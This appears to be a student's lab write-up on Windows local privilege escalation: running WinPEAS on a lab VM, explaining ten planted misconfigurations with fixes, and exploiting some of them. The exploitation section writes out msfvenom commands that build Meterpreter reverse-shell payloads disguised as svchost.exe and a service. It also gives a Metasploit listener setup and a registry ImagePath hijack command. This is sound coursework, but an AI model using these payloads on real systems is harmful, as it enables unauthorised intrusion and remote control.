# Setting Up WinPEAS on the host VM

Setting up WinPEAS to enumerate any possible privilege escalation paths required for me to first download the script used [found here](https://github.com/peass-ng/PEASS-ng/releases/tag/20260901-a029e205). Because I was intending to use the winPEAS.ps1 script for this, I had to download the whole repository, as it's not on the releases as an included asset. Naturally, windows defender immediately flagged that the repository was malicious, so i ended up having to go into windows defender, looking at its threat history, and reverting the removal of the assets used.

Verifying that the repository that I downloaded was authentic, I checked to see what the hash of the .ps1 from the repository was from the release that i used. In this case, unfortunately, the repository didn't have any method to verify downloads against what was in the repository. Regardless, I verified that the download was correct by downloading the file on both the target vm and the kali box, and ensuring that the hashes were the same. Whilst this shows that downloads are the same across platforms, it doesn't verify its authenticity against the repo. The SHA256 of the Winpeas.ps1 was 20122BF2BB2EC53BF6D5B83D55BC8AAD23EEDA3C78C8223BE3805566AEA5CB42.

To run WinPEAS, I had to ensure that I changed my localexecution policy to bypass for the current user to run this script, as well as capturing all outputs to compare against later down the line.  In all, I ran the following command to run winpeas:
```
Set-ExecutionPolicy Bypass CurrentUser
.\winpeas.ps1 *> inital_run.txt
```
Unfortunately, as has been documented with others in class, the limited resources available to the VM made winpeas eventually freeze up. So after about ~15-20m I closed out winpeas. The biggest factors that affect this process was the overall size of the VM, and how much resources that it had access to.  
To interpret Winpeas output, I refered to the initial banner that winpeas produces when ran. 

<img width="1291" height="968" alt="image" src="https://github.com/user-attachments/assets/1a63200c-dd3e-4f16-83b5-7f9611f5aab6" />

So: 
- Red Text indicates misconfiguration or special permissions over an object
- Green Text indicates correct configurations
- (Dark) Blue texts indicates the titles of any tests ran
- Yellow Text links to references / resources.

# Documenting the 10 vulnerabilities introduced with the winlocalprivescalation

## Unquoted Service Path
This vulnerability exploits how service executables paths are parsed. For a service, if an unquoted executable path is used when created, and in combination to using a path with spaces in it, the ability to hijack the service via that executable path is available. Due to how Windows processes the execution path of services, if its unquoted and contains spaces, it’l look for the first space and use everything left of it as the executable (appending .exe to the end of it), and everything else as arguments. For example, if the services path was set to `\Program Files\bad service 1\badservice.exe` , windows would first search for `\Program.exe` and use `Files\bad service 1\badservice.exe` as arguments. If Windows cant find or execute that, it'll go onto the next path, so in this example `\Program Files\bad.exe`
To exploit this vulnerability, if any of the paths in the executable path are writable to, being able to place an executable that follows the name of that path could allow that executable to be ran in place of the intended service. In addition, if that service was intended to be ran with elevated privileges, that executable will be ran in place with elevated privileges, i.e, privilege escalation.
- To fix this vulnerability, the best method is to enumerate all available services and determine if any are using unquoted paths (`wmic service get name,pathname,displayname,startmode | findstr /i auto)`. If any are using unquoted execution paths enclose them in double quotes.
### References 
https://isgovern.com/blog/how-to-fix-the-windows-unquoted-service-path-vulnerability/
https://medium.com/@SumitVerma101/windows-privilege-escalation-part-1-unquoted-service-path-c7a011a8d8ae 
## Always Install Elevated
The always install elevated lpe method utilizes the `HKCU\software\policies\micosoft\windows\installer\AlwaysInstallElevated` and `HKLM\software\policies\micosoft\windows\installer\AlwaysInstallElevated` registry entries, which allows for any unprivileged users to run installers with elevated privileges. This can be exploited by utilizing  malicious .msi installers.
- To fix, don't use/ remove the AlwaysInstallElevated registry entries.
### References 
https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook/blob/master/Notes/AlwaysInstallElevated.md
## Weak Service Permissions
The weak service permission lpe method utilizes misconfigured permissions in service directories. If a service’s directory dacl’s are misconfigured and allow for writing, unprivileged users can overwrite the intended service image replacing it with an executable that would allow the users to run at the service level that the service uses.
- To fix, ensure that services directories permissions only allow for writing or modification by administrators or whichever account is responsible for the service.
### References
https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook/blob/master/Notes/WeakServicePermissions.md
## Weak Registry Permissions
Weak registry permissions is similar to the weak service permissions, where instead of weak permissions allowing for a user to replace a services intended executable, weak permissions on the registry for that service can allow for unauthorized users to modify the ImagePath of the service, redirecting to their own executable.
To exploit, if the registry for a service is writable, a unprivilaged user can utilize a command like below to replace the executable, and re-run the service to open a elevated shell
`reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\<bad service>" /t REG_EXPAND_SZ /v ImagePath /d "bad executable.exe" /f`

- To fix, ensure that all registry permissions are restricted to privileged users
### References
https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook/blob/master/Notes/WeakRegistryPermissions.md 
## DLL Hijacking 
DLL hijacking is the method of exploiting how some misconfigured / weak services may load their libraries (DLLs). If a service dynamically loads their libraries from a insecure path or without a fully qualified path, a unauthorized user can insert DLLs in areas that could allow for the DLL to be executed at a elevated privilege level.
Example could be a service that loads its libraries from a library directory, and if that directory is writable, a user could put a DLL in an directory that gives priority over the intended library via windows DLL search order. Giving them a basic shell when run, allowing them to get a elevated shell whenever that service runs.
- To mitigate, ensure that services load libraries from a secured directory, as well as using a fully qualified path for libraries to prevent hijacking from being lower in the DLL search order.
### References
https://support.microsoft.com/en-us/servicing/os/windows/2017/01/secure-loading-of-libraries-to-prevent-dll-preloading-attacks 
## Missing Service Binary
This lpe method is similar to the unsecure service/registry permissions, in which a misconfigured service that points to a non-existent executable. If that directory is writable, a user can just drop in their own executable that goes where the service’s intended executable would’ve gone.
- Fixing would include ensuring that a services’ executable exists when created, and securing the service directory.
## Writable PATH Directory
Writable Path directory bypass uses how Windows uses the PATH variable to search for the executables to be used. When looking for an executable,  if a directory in the PATH has that executable, windows will use that program for execution, irregardless of the intended location of the actual executable. So if a directory on the PATH variable comes before some programs that are ran at a higher privilege level, and is writable, an attacker may be able to place a executable/library that will run in place of the correct executable/library. In addition, if a service is trying to load a non-existent library/program, it’ll try all available programs on the path, which could eventually load the malicious program.
Exploitation example could be a service that tries loading a non-existent library like `wlanapi.dll` on windows server, and a user adds a RAT posing as wlanapi.dll in the writable directory on the path, allowing the RAT to be loaded via the service/program.
- To fix, ensure that users cannot write to any directories in $PATH
### References
https://www.praetorian.com/blog/red-team-local-privilege-escalation-writable-system-path-privilege-escalation-part-1/ 
## Startup Folder Permissions
The Startup Folder Permissions lpe method can exploit the nature of the startup folder that gets ran whenever a user logs on. If the directory that stores these startup programs is stored has incorrect permissions (`C:\ProgramData\Microsoft\Windows\Start Menu\Programs\`), a user can add a program to the directory. Now anytime that a user logs on, the program can be executed, so if a administrator logs on, that program is ran with elevated permissions.
- To fix, ensure that writing permissions on the startup folder is correctly set.
### References
https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook/blob/master/Notes/LogonAutostartExecutionStartupFolder.md 
## Unattend.xml With Permissions
Unattend.xml or answer files are generally used during setup to automatically configure aspects of the deployment, such as the joining of domains, setting up the administrator account or other accounts. This unfortunately can include passwords stored as plaintext of those created accounts. 
To exploit, a user can find the `unattend.xml` file used in deployment and just use the plaintext passwords to login.
To Fix, have the `unattend.xml` delete itself after setup, or ensure that the `unattend.xml` is curated to use pre-hased passwords during setup so the plaintext version of the password is never given.
### References
https://www.immersivelabs.com/resources/blog/the-return-of-unattend-xml-revenge-of-the-cleartext-credentials 
https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/update-windows-settings-and-scripts-create-your-own-answer-file-sxs?view=windows-11 
## Scheduled Task - Scheduled Task
The Scheduled Task lpe method is in the same vein as the other methods that rely on misconfiguration in windows services. If a task is created with elevated permissions, and uses a unquoted path variable, or its executable is in a writable directory, the same methods can be utilized to replace the intended program with a malicious program that runs at elevated privileges. 
Fixes are the same as the other service based lpe’s, including ensuring that the executable path is fully quoted and write protected. 


# Re-Running WinPEAS and identifying introduced vulnurabilities.
After Re-running WinPEAS after using the script to setup this lab, I captured all of the output into `second_run.txt`


The following Screenshots/Entries show each of the vulnurabilities that WinPEAS identified after I setup the lab.
***

1. Unquoted Service Path: 
 <img width="497" height="234" alt="Screenshot 2026-09-04 at 11 54 45 AM" src="https://github.com/user-attachments/assets/4fea1ec5-5d70-46ac-b060-350e23d30291" />

***

2. AlwaysInstallElevated
 <img width="806" height="133" alt="Screenshot 2026-09-04 at 11 56 41 AM" src="https://github.com/user-attachments/assets/d51d46e8-b036-4366-a551-213dbd9e5be6" />

***

3. Weak Service Permissions
<img width="806" height="133" alt="Screenshot 2026-09-04 at 12 09 41 PM" src="https://github.com/user-attachments/assets/0c4337dc-2e33-444d-9adc-2d56f29316cf" />

***

4. Weak Registry Permissions

<img width="806" height="133" alt="Screenshot 2026-09-04 at 12 12 12 PM" src="https://github.com/user-attachments/assets/e6795798-a2a0-4115-9de3-cdc37fd5c5ee" />

***

5. DLL Hijacking

<img width="806" height="133" alt="Screenshot 2026-09-04 at 12 13 09 PM" src="https://github.com/user-attachments/assets/2aaecb1e-6329-4fe0-838b-aafdc0e54441" />

***


6. Missing Service Binary

**Note: No direct log in WinPEAS mentioning the binary is missing, might be due to process froze before doing a test for this!**

<img width="806" height="133" alt="Screenshot 2026-09-04 at 12 14 03 PM" src="https://github.com/user-attachments/assets/be670e2f-377a-46cb-ba73-35936122bd60" />
<img width="806" height="86" alt="Screenshot 2026-09-04 at 12 14 32 PM" src="https://github.com/user-attachments/assets/5d7f3abf-7757-46ee-8e45-8eda003c8b5b" />

***

7. Writable PATH Directory

**Note: No direct log in WinPEAS mentioning the writable PATH directory, might be due to the process freezing before doing a test for this!** 
*** 

8. Startup Folder Permissions

<img width="870" height="86" alt="image" src="https://github.com/user-attachments/assets/9cf38d5f-7fed-46b8-8714-32cfebbedae6" />


*** 

9. Unattend.xml with credentials

**Note: No direct log in WinPEAS finding credentials in unattend.xml, might be due to the process freezing before doing a test for this!** 
***

10. Misconfigured Scheduled Task

**Note: No direct log in WinPEAS regarding the misconfigured Scheduled task, might be due to the process freezing before doing a test for this!** 
***

# Task 4. Exploitation

## Setting up the RAT 
Using mfsvenom, to setting up a RAT to disguised as a normal executable: 
`msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.17.29 LPORT=9898 -f exe > svchost.exe
And then to generate the RAT disguised as a malicious service
`msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.17.29 LPORT=9898 -f exe-service > missing.exe`

Using the simple webserver, I hosted those two RATs, and subsequently downloaded them on the target machine.
After, I then setup the listener on the c2 server, using the following:
```
msfconsole -q
use payload windows/meterpreter/reverse_tcp
set LHOST 10.0.17.29
set LPORT 9898
exploit -j
```


# Exploiting 

## Exploit #1, using unquoted paths 
[Videos were to big, link here](https://drive.google.com/file/d/1z0ijQDifXlP5hJhtJIWCB2f2_GLFxVn8/view?usp=sharing)

## Exploit #2, using misconfigured permissions 
**Note:** Was not shown in video, but after exploit 1, I did remove the C:\Program Files\Vulnurable Service\Vulnurable.exe for the next lpe.
Exploit screen_recording p1: [Videos were to big, link here](https://drive.google.com/file/d/1H8d787wpGx18UAsBb05eT4lU-wCVJILu/view?usp=sharing)
Exploit screen recording p2 [Videos were to big, link here](https://drive.google.com/file/d/1vxT66v9Fy73S_5bEiwkY-rIe-xpcj4rX/view?usp=sharing)

## Exploit #3, using misconfigured registry permissions
[Videos to big, linked here](https://drive.google.com/file/d/1kcFyPa6KavX_rOvpJIAfHie-xEL5Eyq5/view?usp=sharing)





